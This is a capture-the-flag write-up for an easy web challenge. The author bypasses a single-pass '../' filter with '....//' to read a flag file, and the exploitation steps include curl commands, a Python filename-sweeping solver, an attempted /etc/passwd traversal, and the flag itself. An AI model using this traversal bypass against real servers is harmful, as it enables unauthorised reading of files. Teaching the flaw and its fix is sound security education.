# Fort Pilar Archive (Web)

**Event:** UNIT7000 CTF | **Category:** Websites | **Difficulty:** Easy | **Date solved:** 29 Nov 2026

---

### In plain English
A website let visitors read documents from one folder and tried to stop them leaving it. The guard only cleaned up its blocked pattern once, so a differently written version slipped through and let me read a file outside the folder.

> A **flag** is the secret code word hidden in each challenge. Finding it proves the challenge was solved.

### The detailed walkthrough
The rest of this page is the step-by-step version, with the commands I used.

---

### Challenge Description

The Fort Pilar archive serves public documents through `view.php?doc=...`, reading files out of a `docs/` directory. A filter removes `../` so visitors can't leave the `docs/` cabinet. The commander's sealed letter is kept in the **archive root** (one level above `docs/`) and I had to read it.

```text
https://7304f4e29e8d.unit7000.site/view.php?doc=<filename>
Filter: strips "../" from the doc parameter
Goal: read the sealed letter in the archive root (one level up from docs/)
```

---

### Reconnaissance

- The endpoint reads a filename from `docs/` via `view.php?doc=`.
- The stated control just removes `../` from the parameter: a string replace.
- The target is one directory **up** from `docs/`.
- The anomaly: a filter that deletes `../` **once** can be defeated by straddling the token so the leftover characters reform it. `....//` → after the inner `../` is removed → `../`.

---

### Exploitation

1. **Baseline a legit doc** to confirm the endpoint works:
   ```bash
   curl -s "https://7304f4e29e8d.unit7000.site/view.php?doc=garrison-orders-1719.txt"
   ```
   Returned document text, so the endpoint is confirmed.

2. **Build the bypass.** Target is one level up, and the strip is single-pass, so one `....//` is enough:
   ```text
   view.php?doc=....//<filename>
   ```

3. **Find the filename.** It wasn't given, so I swept likely names in the root against `....//<name>` and watched status codes (see `fort-pilar-archive/solve.py`). `flag.txt` was the hit:
   ```text
   [200] ....//flag.txt   -> "SEALED LETTER OF THE COMMANDER  If you are reading this, the..."
   [404] ....//letter.txt -> "Document not found."
   (all other candidates 404)
   ```

4. **Read the letter / flag:**
   ```bash
   curl -s "https://7304f4e29e8d.unit7000.site/view.php?doc=....//flag.txt"
   ```

---

### Pivots & Dead Ends

- **Tried:** raw `../../../../etc/passwd` → **Result:** filtered/blocked → **Why:** the `../` is exactly what the filter strips → **Pivot to:** the `....//` straddle trick.
- **Tried:** guessing letter filenames `letter.txt`, `commander.txt`, `sealed-letter.txt`, etc. → **Result:** all 404 → **Pivot to:** `flag.txt`, which hit.

---

### Solver Script

`fort-pilar-archive/solve.py`

```python
import requests

BASE = "https://7304f4e29e8d.unit7000.site/view.php"
# single "../" strip  ->  "....//" collapses back to "../"  -> archive root
candidates = [
    "flag.txt", "letter.txt", "commander.txt", "commanders-letter.txt",
    "sealed-letter.txt", "sealed_letter.txt", "commanders-sealed-letter.txt",
    "secret.txt", "flag",
]
for name in candidates:
    doc = f"....//{name}"
    r = requests.get(BASE, params={"doc": doc})      # requests won't normalise "....//"
    print(f"[{r.status_code}] {doc:35} -> {r.text.strip()[:60]!r}")
```

---

### Flag

`U7{filters_are_not_paths_56711f5363}`

---

### Tools Used

- Python `requests`: sent the `....//` payload literally and swept filenames
- curl (Kali): baseline + final read
- Browser: initial look at the archive

---

### Key Takeaways

- A one-shot `str_replace("../","")` is **not** sanitisation: `....//` reassembles into `../` after the single removal.
- Tooling matters: curl and browsers normalise dot-segments; Python `requests` and raw sockets don't. Pick the client that sends your bytes untouched.
- When a traversal "fails," separate *filter beat me* from *wrong filename* by first proving the bypass against a known file.
